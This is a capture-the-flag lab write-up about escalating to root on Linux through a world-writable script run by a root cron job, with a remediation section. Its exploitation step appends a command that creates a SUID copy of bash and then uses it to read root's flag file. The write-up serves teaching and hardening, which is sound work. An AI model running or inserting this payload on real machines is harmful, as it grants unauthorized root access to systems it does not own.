# Writeup — Lab 04: Writable Cron Job

- **Category:** Privilege Escalation  ·  **Difficulty:** Medium  ·  **Points:** 200
- **Flag:** `NEXIS{wr1t4bl3_cr0n_r00t}`

## Scenario
The student is `student`. A scheduled task runs as root on a fixed interval; the
script it runs is writable by non-root users.

## 1. Enumeration
Inspect scheduled jobs:
```bash
cat /etc/cron.d/maint   # * * * * * root /opt/maint/cleanup.sh
ls -l /opt/maint/cleanup.sh
```
The script is `-rwxrwxrwx` (world-writable) and runs as **root** every minute.

## 2. Exploitation
Append a payload that grants a root shell, then wait one cron cycle:
```bash
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/maint/cleanup.sh
# wait ~60s
/tmp/rootbash -p
cat /root/flag.txt
```

## 3. Flag
```
NEXIS{wr1t4bl3_cr0n_r00t}
```

## 4. Why it worked
A root cron job executing a user-writable script lets any user inject commands
that run with root privileges.

## 5. Remediation
- Scripts run by root cron must be owned by root and not writable by others
  (`chmod 755`, `chown root:root`).
- Store them outside user-writable directories.

## References
- HackTricks — Cron jobs: https://book.hacktricks.xyz/linux-hardening/privilege-escalation#cron-jobs
- TryHackMe — Linux PrivEsc (cron): https://tryhackme.com/room/linuxprivesc
